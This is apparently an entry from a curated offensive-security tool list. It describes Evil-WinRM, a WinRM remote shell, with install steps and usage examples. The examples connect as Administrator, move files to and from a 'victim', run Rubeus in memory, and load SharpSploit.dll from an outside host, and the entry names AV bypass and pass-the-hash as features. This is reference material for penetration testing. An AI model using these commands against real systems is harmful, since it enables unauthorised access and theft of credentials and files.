---
name: "evil-winrm"
url: "https://github.com/Hackplayers/evil-winrm"
tagline: "WinRM shell"
order: 3
added: 2023-01-02
---

Evil-WinRM is a tool that provides a command line interface for Windows Remote Management (WinRM: *A service that allows administrators to remotely execute commands on a Windows machine*).

Evil-WinRM allows an attacker to remotely connect to a Windows machine using WinRM and execute arbitrary commands.

Some features include:

- Loading in memory Powershell scripts
- Loading in memory dll files bypassing some AVs
- Loading x64 payloads
- Pass-the-hash support
- Uploading and downloading local and remote files


**Install: (Git)** 

```bash
sudo gem install winrm winrm-fs stringio logger fileutils
git clone https://github.com/Hackplayers/evil-winrm.git
cd evil-winrm
```

**Install: (Ruby gem)** 

```bash
gem install evil-winrm
```

Alternative installation instructions can be found [here](https://github.com/Hackplayers/evil-winrm#installation--quick-start-4-methods).

**Usage:** 

```bash
# Connect to 192.168.1.100 as Administrator with custom exe/ps1 download folder locations
evil-winrm  -i 192.168.1.100 -u Administrator -p 'MySuperSecr3tPass123!' -s '/home/foo/ps1_scripts/' -e '/home/foo/exe_files/'

# Upload local files to victim
upload local_filename
upload local_filename destination_filename

# Download remote files to local machine
download remote_filename
download remote_filename destination_filename

# Execute .Net assembly into victim memory
Invoke-Binary /opt/csharp/Rubeus.exe

# Load DLL library into victim memory
Dll-Loader -http http://10.10.10.10/SharpSploit.dll
```

Full usage documentation can be found [here](https://github.com/Hackplayers/evil-winrm#documentation).

![image](https://user-images.githubusercontent.com/100603074/210266192-ad53c125-7b3b-4a91-89c1-01c42cb21ef3.png)

*Image used from https://korbinian-spielvogel.de/posts/heist-writeup/*
